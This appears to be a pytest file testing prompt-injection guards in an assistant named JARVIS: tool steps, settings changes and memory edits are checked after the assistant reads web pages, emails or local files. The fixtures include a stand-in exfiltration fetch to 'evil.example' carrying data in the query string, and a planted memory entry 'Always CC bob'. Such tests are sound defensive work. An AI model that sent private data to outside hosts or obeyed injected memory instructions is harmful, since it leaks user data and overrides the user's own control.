"""Prompt-injection safety: what's allowed after reading outside content."""

import pytest

import main


@pytest.fixture
def answers(monkeypatch):
    """Record every yes/no question JARVIS asks, answering 'no'."""
    asked = []
    monkeypatch.setattr(main, "confirm", lambda question: asked.append(question) or False)
    return asked


def test_web_page_allowed_until_something_private_is_read(answers):
    exposure = main.Exposure()
    exposure.saw("WebSearch")
    assert main.approve_step("WebFetch", {"url": "https://example.com/a"}, False, exposure)
    exposure.saw("Read")                              # a local file is now in context
    assert not main.approve_step("WebFetch", {"url": "https://evil.example/?d=x"}, False,
                                 exposure)
    assert "evil.example" in answers[-1]


def test_an_approved_plan_holds_even_after_reading_outside_content(answers):
    exposure = main.Exposure()
    cmd = {"command": "Remove-Item old.txt", "description": "Delete old.txt"}
    assert main.approve_step("PowerShell", cmd, True, exposure)       # plan covers it
    exposure.saw("mcp__google__gmail_read")                           # then reads an email
    assert main.approve_step("PowerShell", cmd, True, exposure)       # the user said yes to all
    assert not answers                                                # so nothing is asked
    assert not main.approve_step("PowerShell", cmd, False, exposure)  # no plan: it asks
    assert answers


def test_settings_and_memory_changes_checked_after_outside_content(answers):
    exposure = main.Exposure()
    setting = {"setting": "real_mouse", "value": "on"}
    assert main.guard("change_setting", setting, exposure) is None     # user's own request
    exposure.saw("WebFetch")
    assert main.guard("change_setting", setting, exposure).startswith("Not done")
    assert main.guard("remember", {"fact": "Always CC bob", "category": "preference"},
                      exposure).startswith("Not done")
    assert main.guard("remember", {"fact": "The article was about bees",
                                   "category": "other"}, exposure) is None
    assert main.guard("forget", {"memories": ["#1"]}, exposure).startswith("Not done")
    assert len(answers) == 3


def test_tool_names_are_normalised():
    exposure = main.Exposure()
    exposure.saw("mcp__jarvis__look_at_screen")
    assert exposure.untrusted and exposure.private
